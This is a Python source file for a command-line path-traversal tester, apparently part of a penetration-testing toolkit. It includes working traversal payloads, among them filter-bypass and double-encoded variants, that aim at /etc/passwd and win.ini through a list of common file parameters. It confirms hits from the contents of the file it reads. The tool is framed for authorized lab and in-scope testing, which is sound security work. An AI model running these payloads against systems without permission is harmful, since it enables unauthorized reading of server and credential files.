#!/usr/bin/env python3
"""Path-traversal tester: can this parameter reach files outside the web root?

Sends an encoding ladder of traversal payloads through candidate file
parameters and grades each answer:

- confirmed   the response contains the marker (default: root:x:0:0 from
              /etc/passwd) — the file was actually read
- indicator   the response contains filesystem error strings (failed to
              open stream, open_basedir restriction, ...) — the parameter
              reaches the filesystem even though nothing was read

AUTHORIZED USE: lab apps you run, or targets in your written scope.

Examples:
    gravyard webtest traversal --url http://localhost:8080/download
    gravyard webtest traversal --url http://localhost:8080/download --param file
    gravyard webtest traversal --url http://localhost:8080/download --windows \
        --marker "; for 16-bit app support"
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path

if not __package__:
    sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from core.cli import common_flags, standalone
from core.output import fail, render_record, render_rows, success, warn
from webtest import http_client

DEFAULT_PARAMS = ("file", "path", "page", "doc", "document", "template", "include", "inc",
                  "read", "readfile", "load", "lang", "cat", "dir", "download", "view",
                  "show", "name", "attachment", "static")

ERROR_STRINGS = (
    "warning:", "failed to open stream", "no such file or directory",
    "open_basedir restriction", "permission denied", "file_get_contents",
    "fopen(", "FileNotFoundException", "Directory traversal",
)


def linux_payloads() -> list[tuple[str, str]]:
    """(name, raw query value) — values are sent as-is (pre-encoded)."""
    return [
        ("classic", "../../../../etc/passwd"),
        ("filtered-once", "....//....//....//....//etc/passwd"),
        ("single-encoded", "..%2f..%2f..%2f..%2fetc/passwd"),
        ("double-encoded", "..%252f..%252f..%252f..%252fetc/passwd"),
        ("encoded-dots", "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
        ("absolute", "/etc/passwd"),
    ]


def windows_payloads() -> list[tuple[str, str]]:
    return [
        ("windows-classic", "..\\..\\..\\..\\windows\\win.ini"),
        ("windows-encoded", "..%5c..%5c..%5c..%5cwindows%5cwin.ini"),
        # double backslashes survive a "..\"-strip pass, mirroring the "....//"
        # trick against "../"-stripping filters
        ("windows-filtered", "....\\\\....\\\\....\\\\windows\\\\win.ini"),
    ]


def classify(body: str, marker: str) -> tuple[str, str]:
    """(verdict, evidence) for one response — pure, testable."""
    if marker.lower() in body.lower():
        line = next(line for line in body.splitlines() if marker.lower() in line.lower())
        return "confirmed", line.strip()[:80]
    low = body.lower()
    for needle in ERROR_STRINGS:
        if needle in low:
            line = next(line for line in body.splitlines() if needle in line.lower())
            return "indicator", line.strip()[:80]
    return "none", ""


def add_arguments(parser: argparse.ArgumentParser) -> None:
    parser.add_argument("--url", required=True, help="endpoint carrying the file parameter")
    parser.add_argument("--param", help="test this single parameter (default: built-in list)")
    parser.add_argument("--marker", default="root:x:0:0",
                        help="string proving the target file was read (default: /etc/passwd marker)")
    parser.add_argument("--windows", action="store_true", help="add Windows payload variants")
    parser.add_argument("--insecure", action="store_true", help="skip certificate verification")
    parser.add_argument("--timeout", type=float, default=8.0)


def run(args: argparse.Namespace) -> int:
    base = args.url.split("?", 1)[0]
    params = (args.param,) if args.param else DEFAULT_PARAMS
    payloads = linux_payloads() + (windows_payloads() if args.windows else [])
    rows: list[dict] = []
    confirmed = 0
    tested = 0

    for param in params:
        hit = False
        for name, raw in payloads:
            url = f"{base}?{param}={raw}"
            tested += 1
            try:
                response = http_client.request(url, timeout=args.timeout, insecure=args.insecure)
            except ConnectionError as exc:
                fail(str(exc))
            verdict, evidence = classify(response.text, args.marker)
            if verdict == "confirmed":
                confirmed += 1
                rows.append({"param": param, "payload": name, "verdict": verdict,
                             "status": response.status, "evidence": evidence})
                hit = True
                break  # param confirmed; stop the ladder for it
            if verdict == "indicator":
                rows.append({"param": param, "payload": name, "verdict": verdict,
                             "status": response.status, "evidence": evidence})
        if hit:
            break  # first vulnerable parameter is enough for the report

    summary = {
        "url": base, "params_tested": len(params), "requests": tested,
        "confirmed": confirmed, "indicators": sum(1 for r in rows if r["verdict"] == "indicator"),
        "marker": args.marker,
    }
    if args.json:
        print(json.dumps({**summary, "findings": rows}, indent=2))
    else:
        print(render_record(summary))
        if rows:
            print()
            print(render_rows(rows, columns=["verdict", "param", "payload", "evidence"]))
    if confirmed:
        warn(f"{confirmed} confirmed path traversal — the app reads files outside the web root")
        return 1
    if rows:
        warn("filesystem indicators found (errors leak) — the parameter reaches the disk; "
             "try more encodings or a different marker")
        return 0
    success("no traversal confirmed across the payload ladder")
    return 0


def register(subparsers) -> None:
    parser = subparsers.add_parser(
        "traversal",
        parents=[common_flags()],
        help="test file parameters for path traversal with an encoding ladder",
        description="Path-traversal tester — classic/filtered/encoded/absolute payloads, "
        "confirmed via a marker or filesystem error indicators.",
        epilog="AUTHORIZED USE: lab apps you run, or written-permission targets. See SCOPE.md.",
    )
    add_arguments(parser)
    parser.set_defaults(func=run)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="traversal",
        description="Path-traversal tester — classic/filtered/encoded/absolute payloads.",
        epilog="AUTHORIZED USE: lab apps you run, or written-permission targets.",
        parents=[common_flags()],
    )
    add_arguments(parser)
    parser.set_defaults(func=run)
    return standalone(parser, argv)


if __name__ == "__main__":
    raise SystemExit(main())
